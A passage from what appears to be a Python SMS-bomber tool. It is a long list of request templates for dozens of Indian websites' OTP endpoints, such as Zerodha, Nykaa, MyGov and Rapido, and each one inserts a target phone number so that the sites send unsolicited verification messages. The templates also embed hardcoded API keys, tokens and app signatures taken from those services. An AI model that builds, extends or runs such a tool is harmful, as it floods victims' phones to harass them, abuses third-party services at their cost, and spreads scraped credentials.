        "json": lambda p: {"phone": p},
    },

    # ── Brevistay OTP ──────────────────────────────────────────
    {
        "name": "Brevistay",
        "method": "POST",
        "url": "https://www.brevistay.com/cst/app-api/login",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.brevistay.com",
            "referer": "https://www.brevistay.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"is_otp": 1, "is_password": 0, "mobile": p},
    },

    # ── HourlyRooms OTP ────────────────────────────────────────
    {
        "name": "HourlyRooms",
        "method": "POST",
        "url": "https://web-api.hourlyrooms.co.in/api/signup/sendphoneotp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://hourlyrooms.co.in",
            "referer": "https://hourlyrooms.co.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p},
    },

    # ── MadrasMandi OTP ────────────────────────────────────────
    {
        "name": "MadrasMandi",
        "method": "POST",
        "url": "https://api.madrasmandi.in/api/v1/auth/otp",
        "headers": {
            "content-type": "multipart/form-data",
            "origin": "https://madrasmandi.in",
            "referer": "https://madrasmandi.in/",
            "User-Agent": _UA,
        },
        "data": lambda p: f'------WebKitFormBoundaryBBzDmO8qIRlvPMMZ\r\nContent-Disposition: form-data; name="phone"\r\n\r\n+91{p}\r\n------WebKitFormBoundaryBBzDmO8qIRlvPMMZ--\r\n',
    },

    # ── BharatLoan OTP ─────────────────────────────────────────
    {
        "name": "BharatLoan",
        "method": "POST",
        "url": "https://www.bharatloan.com/login-sbm",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://www.bharatloan.com",
            "Referer": "https://www.bharatloan.com/apply-now",
            "User-Agent": _UA,
        },
        "data": lambda p: f"mobile={p}&current_page=login&is_existing_customer=2",
    },

    # ── Pagarbook OTP ──────────────────────────────────────────
    {
        "name": "Pagarbook",
        "method": "POST",
        "url": "https://api.pagarbook.com/api/v5/auth/otp/request",
        "headers": {
            "content-type": "application/json",
            "origin": "https://web.pagarbook.com",
            "referer": "https://web.pagarbook.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p, "language": 1},
    },

    # ── Vahak OTP ──────────────────────────────────────────────
    {
        "name": "Vahak",
        "method": "POST",
        "url": "https://api.vahak.in/v1/u/o_w",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.vahak.in",
            "referer": "https://www.vahak.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone_number": p, "scope": 0, "is_whatsapp": False},
    },

    # ── Redcliffe Labs OTP ─────────────────────────────────────
    {
        "name": "RedcliffeLabs",
        "method": "POST",
        "url": "https://api.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=false",
        "headers": {
            "content-type": "application/json",
            "origin": "https://redcliffelabs.com",
            "referer": "https://redcliffelabs.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone_number": p, "short": True},
    },

    # ── Ixigo OTP ──────────────────────────────────────────────
    {
        "name": "Ixigo",
        "method": "POST",
        "url": "https://www.ixigo.com/api/v5/oauth/dual/mobile/send-otp",
        "headers": {
            "apikey": "ixiweb\u00212$",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://www.ixigo.com",
            "referer": "https://www.ixigo.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"sixDigitOTP=true&token=1f94cd26e6ace46d55cb10f0f72d29a0c080a14bdfb366d3c549f5000ce0898e514f9bc240f1b66fbf3cb97b65b74665f991767172e62de48edd47e98421d270&resendOnCall=false&prefix=%2B91&resendOnWhatsapp=false&phone={p}",
    },

    # ── 55Club OTP ─────────────────────────────────────────────
    {
        "name": "55Club",
        "method": "POST",
        "url": "https://api.55clubapi.com/api/webapi/SmsVerifyCode",
        "headers": {
            "content-type": "application/json;charset=UTF-8",
            "origin": "https://55club08.in",
            "referer": "https://55club08.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": f"91{p}", "codeType": 1, "language": 0},
    },

    # ── Zerodha OTP ────────────────────────────────────────────
    {
        "name": "Zerodha",
        "method": "POST",
        "url": "https://zerodha.com/account/registration.php",
        "headers": {
            "content-type": "application/json;charset=UTF-8",
            "origin": "https://zerodha.com",
            "referer": "https://zerodha.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile": p, "source": "zerodha", "partner_id": ""},
    },

    # ── Testbook OTP ───────────────────────────────────────────
    {
        "name": "Testbook",
        "method": "POST",
        "url": "https://api.testbook.com/api/v2/mobile/signup",
        "headers": {
            "content-type": "application/json",
            "origin": "https://testbook.com",
            "referer": "https://testbook.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile": p, "signupDetails": {"page": "HomePage", "pagePath": "/", "pageType": "HomePage"}},
    },

    # ── MediBuddy OTP ──────────────────────────────────────────
    {
        "name": "MediBuddy",
        "method": "POST",
        "url": "https://loginprod.medibuddy.in/unified-login/user/register",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.medibuddy.in",
            "referer": "https://www.medibuddy.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"source": "medibuddyInWeb", "platform": "medibuddy", "phonenumber": p, "flow": "Retail-Login-Home-Flow"},
    },

    # ── Beyoung OTP ────────────────────────────────────────────
    {
        "name": "Beyoung",
        "method": "POST",
        "url": "https://www.beyoung.in/api/sendOtp.json",
        "headers": {
            "content-type": "application/json;charset=UTF-8",
            "origin": "https://www.beyoung.in",
            "referer": "https://www.beyoung.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"username": p, "username_type": "mobile", "service_type": 0},
    },

    # ── Wrogn OTP ──────────────────────────────────────────────
    {
        "name": "Wrogn",
        "method": "POST",
        "url": "https://omqkhavcch.execute-api.ap-south-1.amazonaws.com/simplyotplogin/v5/otp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://wrogn.com",
            "referer": "https://wrogn.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"username": f"+91{p}", "type": "mobile", "domain": "wrogn.com"},
    },

    # ── Medkart OTP ────────────────────────────────────────────
    {
        "name": "Medkart",
        "method": "POST",
        "url": "https://app.medkart.in/api/v1/auth/requestOTP",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.medkart.in",
            "referer": "https://www.medkart.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile_no": p},
    },

    # ── Coverfox OTP ───────────────────────────────────────────
    {
        "name": "Coverfox",
        "method": "POST",
        "url": "https://www.coverfox.com/otp/send/",
        "headers": {
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://www.coverfox.com",
            "referer": "https://www.coverfox.com/user-login/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"contact={p}",
    },

    # ── WoodenStreet OTP ───────────────────────────────────────
    {
        "name": "WoodenStreet",
        "method": "POST",
        "url": "https://www.woodenstreet.com/index.php?route=account/forgotten_popup",
        "headers": {
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.woodenstreet.com",
            "referer": "https://www.woodenstreet.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"telephone={p}",
    },

    # ── GoMechanic OTP ─────────────────────────────────────────
    {
        "name": "GoMechanic",
        "method": "POST",
        "url": "https://gomechanic.app/api/v2/send_otp",
        "headers": {
            "Content-Type": "application/json",
            "Origin": "https://gomechanic.in",
            "Referer": "https://gomechanic.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"number": p, "source": "website"},
    },

    # ── LoveLocal OTP ──────────────────────────────────────────
    {
        "name": "LoveLocal",
        "method": "POST",
        "url": "https://homedeliverybackend.mpaani.com/auth/send-otp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.lovelocal.in",
            "referer": "https://www.lovelocal.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone_number": p, "role": "CUSTOMER"},
    },

    # ── TyrePlex OTP ───────────────────────────────────────────
    {
        "name": "TyrePlex",
        "method": "POST",
        "url": "https://www.tyreplex.com/includes/ajax/gfend.php",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://www.tyreplex.com",
            "Referer": "https://www.tyreplex.com/login",
            "User-Agent": _UA,
        },
        "data": lambda p: f"perform_action=sendOTP&mobile_no={p}&action_type=order_login",
    },

    # ── Oxygen Digital OTP ─────────────────────────────────────
    {
        "name": "OxygenDigital",
        "method": "POST",
        "url": "https://oxygendigitalshop.com/graphql",
        "headers": {
            "content-type": "application/json",
            "origin": "https://oxygendigitalshop.com",
            "referer": "https://oxygendigitalshop.com/my-account",
            "User-Agent": _UA,
        },
        "json": lambda p: {"operationName": "sendRegistrationOtp", "variables": {"email_or_otp": f"+91{p}", "isResend": False}},
    },

    # ── UpGrad OTP ─────────────────────────────────────────────
    {
        "name": "UpGrad",
        "method": "POST",
        "url": "https://prod-auth-api.upgrad.com/apis/auth/v5/registration/phone",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.upgrad.com",
            "referer": "https://www.upgrad.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phoneNumber": f"+91{p}"},
    },

    # ── PinkNBlu OTP ───────────────────────────────────────────
    {
        "name": "PinkNBlu",
        "method": "POST",
        "url": "http://www.pinknblu.com/v1/auth/generate/otp",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "http://www.pinknblu.com",
            "Referer": "http://www.pinknblu.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"country_code=%2B91&phone={p}",
    },

    # ── Udaan OTP ──────────────────────────────────────────────
    {
        "name": "Udaan",
        "method": "POST",
        "url": "https://auth.udaan.com/api/otp/send?client_id=udaan-v2",
        "headers": {
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "origin": "https://auth.udaan.com",
            "referer": "https://auth.udaan.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"mobile={p}",
    },

    # ── Xylem OTP ──────────────────────────────────────────────
    {
        "name": "Xylem",
        "method": "POST",
        "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348",
        "headers": {
            "Authorization": "Bearer",
            "Content-Type": "application/json",
            "Referer": "https://www.xylem.live/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile": p, "countryCode": "+91", "firstName": "Anant Ambani"},
    },

    # ── Vidyakul OTP ───────────────────────────────────────────
    {
        "name": "Vidyakul",
        "method": "POST",
        "url": "https://vidyakul.com/signup-otp/send",
        "headers": {
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://vidyakul.com",
            "referer": "https://vidyakul.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"phone={p}",
    },

    # ── WoodenStreet V2 OTP ────────────────────────────────────
    {
        "name": "WoodenStreetV2",
        "method": "POST",
        "url": "https://api.woodenstreet.com/api/v1/register",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.woodenstreet.com",
            "referer": "https://www.woodenstreet.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"firstname": "Astres", "email": "abcdhbdgud77dd@gmail.com", "telephone": p, "password": "abcd@gmail.com#%fd"},
    },

    # ── CaratLane OTP ──────────────────────────────────────────
    {
        "name": "CaratLane",
        "method": "POST",
        "url": "https://www.caratlane.com/cg/dhevudu",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://www.caratlane.com",
            "Referer": "https://www.caratlane.com/register",
        },
        "data": lambda p: f'{{"query":"mutation {{SendOtp(input: {{mobile: \\"{p}\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}}) {{status {{message code}}}}}}"}}',
    },

    # ── Cossouq OTP ────────────────────────────────────────────
    {
        "name": "Cossouq",
        "method": "POST",
        "url": "https://www.cossouq.com/mobilelogin/otp/send",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": _UA,
            "Origin": "https://www.cossouq.com",
            "Referer": "https://www.cossouq.com/",
        },
        "data": lambda p: f"mobilenumber={p}&otptype=register",
    },

    # ── MyImagineStore OTP ─────────────────────────────────────
    {
        "name": "MyImagineStore",
        "method": "POST",
        "url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "User-Agent": _UA,
            "Origin": "https://www.myimaginestore.com",
            "Referer": "https://www.myimaginestore.com/",
        },
        "data": lambda p: f"mobile={p}",
    },

    # ── Otpless OTP ────────────────────────────────────────────
    {
        "name": "Otpless",
        "method": "POST",
        "url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://otpless.com",
            "Referer": "https://otpless.com/",
        },
        "json": lambda p: {"mobile": p, "selectedCountryCode": "+91"},
    },

    # ── Snapmint OTP ───────────────────────────────────────────
    {
        "name": "Snapmint",
        "method": "POST",
        "url": "https://api.snapmint.com/v1/public/sign_up",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://www.snapmint.com",
            "Referer": "https://www.snapmint.com/",
        },
        "json": lambda p: {"phone": p},
    },

    # ── RentoMojo OTP ──────────────────────────────────────────
    {
        "name": "RentoMojo",
        "method": "POST",
        "url": "https://www.rentomojo.com/api/RMUsers/isNumberRegistered",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://www.rentomojo.com",
            "Referer": "https://www.rentomojo.com/",
        },
        "json": lambda p: {"phone": p},
    },

    # ── Wellness Forever OTP ───────────────────────────────────
    {
        "name": "WellnessForever",
        "method": "POST",
        "url": "https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": _UA,
            "Origin": "https://paalam.wellnessforever.in",
            "Referer": "https://paalam.wellnessforever.in/",
        },
        "data": lambda p: f"method=firstRegisterApi&data={{\"customerMobile\":\"{p}\",\"generateOtp\":\"true\"}}",
    },

    # ── Lifestyle Stores OTP ───────────────────────────────────
    {
        "name": "LifestyleStores",
        "method": "POST",
        "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://www.lifestylestores.com",
            "Referer": "https://www.lifestylestores.com/",
        },
        "json": lambda p: {"signInMobile": p, "channel": "sms"},
    },

    # ── HomeTriangle OTP ───────────────────────────────────────
    {
        "name": "HomeTriangle",
        "method": "POST",
        "url": "https://hometriangle.com/api/partner/xauth/signup/otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://hometriangle.com",
            "Referer": "https://hometriangle.com/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── Nuvama Wealth OTP ──────────────────────────────────────
    {
        "name": "NuvamaWealth",
        "method": "POST",
        "url": "https://nma.nuvamawealth.com/edelmw-content/content/otp/register",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://nma.nuvamawealth.com",
            "Referer": "https://nma.nuvamawealth.com/",
        },
        "json": lambda p: {"mobileNo": p, "emailID": "test@example.com"},
    },

    # ── Charzer OTP ────────────────────────────────────────────
    {
        "name": "Charzer",
        "method": "POST",
        "url": "https://api.charzer.com/auth-service/send-otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.charzer.com",
            "Referer": "https://api.charzer.com/",
        },
        "json": lambda p: {"mobile": p, "appSource": "CHARZER_APP"},
    },

    # ── MyHubble Money OTP ─────────────────────────────────────
    {
        "name": "MyHubbleMoney",
        "method": "POST",
        "url": "https://api.myhubble.money/v1/auth/otp/generate",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.myhubble.money",
            "Referer": "https://api.myhubble.money/",
        },
        "json": lambda p: {"phoneNumber": p, "channel": "SMS"},
    },

    # ── Tata Capital Business OTP ──────────────────────────────
    {
        "name": "TataCapital-Business",
        "method": "POST",
        "url": "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://businessloan.tatacapital.com",
            "Referer": "https://businessloan.tatacapital.com/",
        },
        "json": lambda p: {"mobileNumber": p, "deviceOs": "Android", "sourceName": "MitayeFaasleWebsite"},
    },

    # ── DealShare OTP ──────────────────────────────────────────
    {
        "name": "DealShare",
        "method": "POST",
        "url": "https://services.dealshare.in/userservice/api/v1/user-login/send-login-code",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://services.dealshare.in",
            "Referer": "https://services.dealshare.in/",
        },
        "json": lambda p: {"mobile": p, "hashCode": "k387IsBaTmn"},
    },

    # ── Housing.com OTP ────────────────────────────────────────
    {
        "name": "HousingCom",
        "method": "POST",
        "url": "https://login.housing.com/api/v2/send-otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://login.housing.com",
            "Referer": "https://login.housing.com/",
        },
        "json": lambda p: {"phone": p, "country_url_name": "in"},
    },

    # ── Khatabook OTP ──────────────────────────────────────────
    {
        "name": "Khatabook",
        "method": "POST",
        "url": "https://api.khatabook.com/v1/auth/request-otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.khatabook.com",
            "Referer": "https://api.khatabook.com/",
        },
        "json": lambda p: {"phone": p, "app_signature": "wk+avHrHZf2"},
    },

    # ── Netmeds OTP ────────────────────────────────────────────
    {
        "name": "Netmeds",
        "method": "POST",
        "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://apiv2.netmeds.com",
            "Referer": "https://apiv2.netmeds.com/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── Nykaa OTP ──────────────────────────────────────────────
    {
        "name": "Nykaa",
        "method": "POST",
        "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": _UA,
            "Origin": "https://www.nykaa.com",
            "Referer": "https://www.nykaa.com/",
        },
        "data": lambda p: f"source=sms&app_version=3.0.9&mobile_number={p}&platform=ANDROID&domain=nykaa",
    },

    # ── RummyCircle OTP ────────────────────────────────────────
    {
        "name": "RummyCircle",
        "method": "POST",
        "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://www.rummycircle.com",
            "Referer": "https://www.rummycircle.com/",
        },
        "json": lambda p: {"mobile": p, "isPlaycircle": False},
    },

    # ── Animall OTP ────────────────────────────────────────────
    {
        "name": "Animall",
        "method": "POST",
        "url": "https://animall.in/zap/auth/login",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://animall.in",
            "Referer": "https://animall.in/",
        },
        "json": lambda p: {"phone": p, "signupPlatform": "NATIVE_ANDROID"},
    },

    # ── Entri OTP ──────────────────────────────────────────────
    {
        "name": "Entri",
        "method": "POST",
        "url": "https://entri.app/api/v3/users/check-phone/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://entri.app",
            "Referer": "https://entri.app/",
        },
        "json": lambda p: {"phone": p},
    },

    # ── Cosmofeed OTP ──────────────────────────────────────────
    {
        "name": "Cosmofeed",
        "method": "POST",
        "url": "https://prod.api.cosmofeed.com/api/user/authenticate",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://prod.api.cosmofeed.com",
            "Referer": "https://prod.api.cosmofeed.com/",
        },
        "json": lambda p: {"phone": p, "version": "1.4.28"},
    },

    # ── Aakash OTP ─────────────────────────────────────────────
    {
        "name": "Aakash",
        "method": "POST",
        "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://antheapi.aakash.ac.in",
            "Referer": "https://antheapi.aakash.ac.in/",
        },
        "json": lambda p: {"mobile_number": p, "activity_type": "aakash-myadmission"},
    },

    # ── Revv OTP ───────────────────────────────────────────────
    {
        "name": "Revv",
        "method": "POST",
        "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://st-core-admin.revv.co.in",
            "Referer": "https://st-core-admin.revv.co.in/",
        },
        "json": lambda p: {"mobile": p, "deviceType": "website"},
    },

    # ── DeHaat OTP ─────────────────────────────────────────────
    {
        "name": "DeHaat",
        "method": "POST",
        "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://oidc.agrevolution.in",
            "Referer": "https://oidc.agrevolution.in/",
        },
        "json": lambda p: {"mobile": p, "client_id": "kisan-app"},
    },

    # ── Spencer's OTP ──────────────────────────────────────────
    {
        "name": "Spencers",
        "method": "POST",
        "url": "https://jiffy.spencers.in/user/auth/otp/send",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://jiffy.spencers.in",
            "Referer": "https://jiffy.spencers.in/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── PayMe India OTP ────────────────────────────────────────
    {
        "name": "PayMeIndia",
        "method": "POST",
        "url": "https://api.paymeindia.in/api/v2/authentication/phone_no_verify/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.paymeindia.in",
            "Referer": "https://api.paymeindia.in/",
        },
        "json": lambda p: {"phone": p, "app_signature": "S10ePIIrbH3"},
    },

    # ── Shopper's Stop OTP ─────────────────────────────────────
    {
        "name": "ShoppersStop",
        "method": "POST",
        "url": "https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://www.shoppersstop.com",
            "Referer": "https://www.shoppersstop.com/",
        },
        "json": lambda p: {"mobile": p, "type": "SIGNIN_WITH_MOBILE"},
    },

    # ── PokerBaazi OTP ─────────────────────────────────────────
    {
        "name": "PokerBaazi",
        "method": "POST",
        "url": "https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://nxtgenapi.pokerbaazi.com",
            "Referer": "https://nxtgenapi.pokerbaazi.com/",
        },
        "json": lambda p: {"mobile": p, "mfa_channels": "phno"},
    },

    # ── My11Circle OTP ─────────────────────────────────────────
    {
        "name": "My11Circle",
        "method": "POST",
        "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp",
        "headers": {
            "Content-Type": "application/json;charset=UTF-8",
            "User-Agent": _UA,
            "Origin": "https://www.my11circle.com",
            "Referer": "https://www.my11circle.com/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── MamaEarth OTP ──────────────────────────────────────────
    {
        "name": "MamaEarth",
        "method": "POST",
        "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://auth.mamaearth.in",
            "Referer": "https://auth.mamaearth.in/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── HealthMug OTP ──────────────────────────────────────────
    {
        "name": "HealthMug",
        "method": "POST",
        "url": "https://api.healthmug.com/account/createotp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.healthmug.com",
            "Referer": "https://api.healthmug.com/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── Kredily OTP ────────────────────────────────────────────
    {
        "name": "Kredily",
        "method": "POST",
        "url": "https://app.kredily.com/ws/v1/accounts/send-otp/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://app.kredily.com",
            "Referer": "https://app.kredily.com/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── Tata Motors OTP ────────────────────────────────────────
    {
        "name": "TataMotors",
        "method": "POST",
        "url": "https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://cars.tatamotors.com",
            "Referer": "https://cars.tatamotors.com/",
        },
        "json": lambda p: {"mobile": p, "sendOtp": "true"},
    },

    # ── Moglix OTP ─────────────────────────────────────────────
    {
        "name": "Moglix",
        "method": "POST",
        "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://apinew.moglix.com",
            "Referer": "https://apinew.moglix.com/",
        },
        "json": lambda p: {"mobile": p, "buildVersion": "24.0"},
    },

    # ── TrulyMadly OTP ─────────────────────────────────────────
    {
        "name": "TrulyMadly",
        "method": "POST",
        "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://app.trulymadly.com",
            "Referer": "https://app.trulymadly.com/",
        },
        "json": lambda p: {"mobile": p, "locale": "IN"},
    },

    # ── Apna OTP ───────────────────────────────────────────────
    {
        "name": "Apna",
        "method": "POST",
        "url": "https://production.apna.co/api/userprofile/v1/otp/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://production.apna.co",
            "Referer": "https://production.apna.co/",
        },
        "json": lambda p: {"mobile": p, "hash_type": "play_store"},
    },

    # ── Swipe OTP ──────────────────────────────────────────────
    {
        "name": "Swipe",
        "method": "POST",
        "url": "https://app.getswipe.in/api/user/mobile_login",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://app.getswipe.in",
            "Referer": "https://app.getswipe.in/",
        },
        "json": lambda p: {"mobile": p, "resend": True},
    },

    # ── More Retail OTP ────────────────────────────────────────
    {
        "name": "MoreRetail",
        "method": "POST",
        "url": "https://omni-api.moreretail.in/api/v1/login/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://omni-api.moreretail.in",
            "Referer": "https://omni-api.moreretail.in/",
        },
        "json": lambda p: {"mobile": p, "hash_key": "XfsoCeXADQA"},
    },

    # ── Country Delight OTP ────────────────────────────────────
    {
        "name": "CountryDelight",
        "method": "POST",
        "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.countrydelight.in",
            "Referer": "https://api.countrydelight.in/",
        },
        "json": lambda p: {"mobile": p, "platform": "Android", "mode": "new_user"},
    },

    # ── Rapido OTP ─────────────────────────────────────────────
    {
        "name": "Rapido",
        "method": "POST",
        "url": "https://customer.rapido.bike/api/otp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://customer.rapido.bike",
            "Referer": "https://customer.rapido.bike/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── BetterHalf OTP ─────────────────────────────────────────
    {
        "name": "BetterHalf",
        "method": "POST",
        "url": "https://api.betterhalf.ai/v2/auth/otp/send/",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://api.betterhalf.ai",
            "Referer": "https://api.betterhalf.ai/",
        },
        "json": lambda p: {"mobile": p, "isd_code": "91"},
    },

    # ── Mpokket OTP ────────────────────────────────────────────
    {
        "name": "Mpokket",
        "method": "POST",
        "url": "https://web-api.mpokket.in/registration/sendOtp",
        "headers": {
            "Content-Type": "application/json",
            "User-Agent": _UA,
            "Origin": "https://web-api.mpokket.in",
            "Referer": "https://web-api.mpokket.in/",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── MyGov OTP ──────────────────────────────────────────────
    {
        "name": "MyGov",
        "method": "GET",
        "url": lambda p: f"https://auth.mygov.in/regapi/register_api_ver1/?&api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={p}&gender=male",
        "headers": {
            "User-Agent": _UA,
        },
    },

    # ── BigCash OTP ────────────────────────────────────────────
    {
        "name": "BigCash",
        "method": "GET",
        "url": lambda p: f"https://www.bigcash.live/sendsms.php?mobile={p}&ip=192.168.1.1",
        "headers": {
            "Referer": "https://www.bigcash.live/games/poker",
            "User-Agent": _UA,
        },
    },

    # ── WorkIndia OTP ──────────────────────────────────────────
    {
        "name": "WorkIndia",
        "method": "GET",
        "url": lambda p: f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={p}&version_number=623",
        "headers": {
            "User-Agent": _UA,
        },
    },

    # ── CodFirm OTP ────────────────────────────────────────────
    {
        "name": "CodFirm",
        "method": "GET",
        "url": lambda p: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{p}&email=&storeUrl=bellavita1.myshopify.com",
        "headers": {
            "User-Agent": _UA,
        },
    },

    # ── AstroSage OTP ──────────────────────────────────────────
    {
        "name": "AstroSage",
        "method": "GET",
        "url": lambda p: f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={p}",
        "headers": {
            "User-Agent": _UA,
        },
    },

    # ── Vyapar OTP ─────────────────────────────────────────────
    {
        "name": "Vyapar",
        "method": "GET",
        "url": lambda p: f"https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={p}",
        "headers": {
            "User-Agent": _UA,
        },
    },

    # ── ConfirmTkt OTP ─────────────────────────────────────────
    {
        "name": "ConfirmTkt",
        "method": "GET",
